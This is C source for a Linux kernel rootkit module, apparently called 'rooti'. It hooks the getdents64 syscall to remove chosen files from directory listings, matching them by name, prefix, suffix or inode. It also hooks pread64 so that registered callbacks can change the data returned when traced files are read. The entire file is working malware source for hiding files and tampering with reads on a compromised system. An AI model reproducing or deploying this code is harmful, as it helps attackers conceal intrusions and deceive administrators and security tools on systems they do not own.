#include <linux/types.h>
#include <linux/list.h>
#include <linux/rculist.h>
#include <linux/rcupdate.h>
#include <linux/dirent.h>
#include <linux/namei.h>
#include <linux/path.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/mutex.h>
#include "../config.h"
#include "../utils.h"
#include "../hook.h"
#include "file.h"

static asmlinkage long (*rooti_getdents64_orig)(const struct pt_regs *regs);
static asmlinkage long (*rooti_pread64_orig)(const struct pt_regs *regs);

static DEFINE_MUTEX(rooti_file_mutex);
static LIST_HEAD(rooti_hidden_files);
static LIST_HEAD(rooti_traced_files);

struct rooti_file_ref *rooti_file_reference(const char *name)
{
    struct rooti_file_ref *ref;
    int err;

    ref = kzalloc(sizeof(*ref), GFP_KERNEL);
    if (ref == NULL) {
        ROOTI_DEBUG("failed to allocate memory");
        goto error;
    }

    err = kern_path(name, LOOKUP_FOLLOW, &ref->path);
    if (err) {
        ROOTI_DEBUG("kern_path() failed: %d", err);
        goto error;
    }

    return ref;

error:
    kfree(ref);
    return NULL;
}

void rooti_file_release(struct rooti_file_ref *ref)
{
    path_put(&ref->path);
    kfree(ref);
}

static bool rooti_should_filter_file_by_name(struct linux_dirent64 *entry)
{
    for (int i = 0; i < rooti_config.hidden_files_len; i++) {
        if (strcmp(rooti_config.hidden_files[i], entry->d_name) == 0) {
            return true;
        }
    }

    return false;
}

static bool rooti_should_filter_file_by_prefix(struct linux_dirent64 *entry)
{
    size_t filename_len = strlen(entry->d_name);
    size_t prefix_len;

    for (int i = 0; i < rooti_config.hidden_files_prefixes_len; i++) {
        prefix_len = strlen(rooti_config.hidden_files_prefixes[i]);
        if (filename_len < prefix_len)
           continue;

        if (memcmp(rooti_config.hidden_files_prefixes[i],
            entry->d_name, prefix_len) == 0)
                return true;
    }

    return false;
}

static bool rooti_should_filter_file_by_suffix(struct linux_dirent64 *entry)
{
    size_t filename_len = strlen(entry->d_name);
    size_t suffix_len;

    for (int i = 0; i < rooti_config.hidden_files_suffixes_len; i++) {
        suffix_len = strlen(rooti_config.hidden_files_suffixes[i]);
        if (filename_len < suffix_len)
            continue;

        if (memcmp(rooti_config.hidden_files_suffixes[i],
            entry->d_name + (filename_len - suffix_len), suffix_len) == 0)
                return true;
    }

    return false;
}

static bool rooti_should_filter_file_by_ref(struct file *dir, struct linux_dirent64 *entry)
{
    struct rooti_file_ref *ref;
    struct path path;
    bool matched = false;
    int err;

    err = vfs_path_lookup(
        dir->f_path.dentry, dir->f_path.mnt,
        entry->d_name, LOOKUP_FOLLOW, &path);
    if (err)
        return false;

    rcu_read_lock();
    list_for_each_entry_rcu(ref, &rooti_hidden_files, list) {
        if (d_inode(ref->path.dentry) == d_inode(path.dentry)) {
            matched = true;
            break;
        }
    }
    rcu_read_unlock();
    path_put(&path);

    return matched;
}

static bool rooti_should_filter_file(struct file *dir, struct linux_dirent64 *entry)
{
    return (
        rooti_should_filter_file_by_name(entry)   ||
        rooti_should_filter_file_by_prefix(entry) ||
        rooti_should_filter_file_by_suffix(entry) ||
        rooti_should_filter_file_by_ref(dir, entry)
    );
}

static size_t rooti_filter_files(struct file *dir, struct linux_dirent64 *buf, size_t size)
{
    struct linux_dirent64 *entry;
    size_t offset = 0;

    while (offset < size) {
        entry = (void *)buf + offset;

        if (rooti_should_filter_file(dir, entry)) {
            size -= entry->d_reclen;
            memmove(entry, (void *)entry + entry->d_reclen, size - offset);
        }
        else
            offset += entry->d_reclen;
    }

    return size;
}

static asmlinkage long rooti_getdents64_hook(const struct pt_regs *regs)
{
    struct linux_dirent64 *buf = NULL;
    struct file *dir;
    size_t size;
    size_t nfailed;

    size = rooti_getdents64_orig(regs);
    if (size < 0)
        goto out;

    dir = fget(regs->di);
    if (dir == NULL) {
        ROOTI_DEBUG("fget() failed");
        goto out;
    }

    buf = kmalloc(size, GFP_KERNEL);
    if (buf == NULL) {
        ROOTI_DEBUG("failed to allocate memory");
        goto cleanup;
    }

    nfailed = copy_from_user(buf, (void *)regs->si, size);
    if (nfailed > 0) {
        ROOTI_DEBUG("copy_from_user() failed: %lu", nfailed);
        goto cleanup;
    }

    size = rooti_filter_files(dir, buf, size);

    nfailed = copy_to_user((void *)regs->si, buf, size);
    if (nfailed > 0) {
        ROOTI_DEBUG("copy_to_user() failed: %lu", nfailed);
        goto cleanup;
    }

cleanup:
    kfree(buf);
    fput(dir);
out:
    return size;
}

static asmlinkage long rooti_pread64_hook(const struct pt_regs *regs) {
    struct rooti_file_trace_ops *ops;
    struct file *file;
    struct inode *inode;
    size_t size;
    int err;

    size = rooti_pread64_orig(regs);
    if (size < 0)
        goto out;

    file = fget(regs->di);
    if (file == NULL) {
        ROOTI_DEBUG("fget() failed");
        goto out;
    }

    rcu_read_lock();
    list_for_each_entry_rcu(ops, &rooti_traced_files, list) {
        inode = d_inode(ops->ref.path.dentry);
        if (file->f_inode == inode && ops->cbs.read) {
            err = ops->cbs.read((char *)regs->si, &size);
            if (err)
                break;
        }
    }
    rcu_read_unlock();
    fput(file);

out:
    return size;
}

static struct rooti_hook rooti_file_hooks[] = {
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_getdents64"), rooti_getdents64_hook, &rooti_getdents64_orig),
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_pread64"), rooti_pread64_hook, &rooti_pread64_orig),
};

void rooti_file_hide(struct rooti_file_ref *ref)
{
    mutex_lock(&rooti_file_mutex);
    list_add_tail_rcu(&ref->list, &rooti_hidden_files);
    mutex_unlock(&rooti_file_mutex);
}

void rooti_file_unhide(struct rooti_file_ref *ref)
{
    mutex_lock(&rooti_file_mutex);
    list_del(&ref->list);
    mutex_unlock(&rooti_file_mutex);
}

void rooti_file_trace(struct rooti_file_trace_ops *ops)
{
    mutex_lock(&rooti_file_mutex);
    list_add_tail_rcu(&ops->list, &rooti_traced_files);
    mutex_unlock(&rooti_file_mutex);
}

void rooti_file_untrace(struct rooti_file_trace_ops *ops)
{
    mutex_lock(&rooti_file_mutex);
    list_del(&ops->list);
    mutex_unlock(&rooti_file_mutex);
}

int rooti_file_module_load(void)
{
    int err;

    err = rooti_hooks_install(rooti_file_hooks, ARRAY_SIZE(rooti_file_hooks));
    if (err) {
        ROOTI_DEBUG("rooti_hooks_install() failed: %d", err);
        return err;
    }

    return 0;
}

void rooti_file_module_unload(void)
{
    rooti_hooks_uninstall(rooti_file_hooks, ARRAY_SIZE(rooti_file_hooks));
}
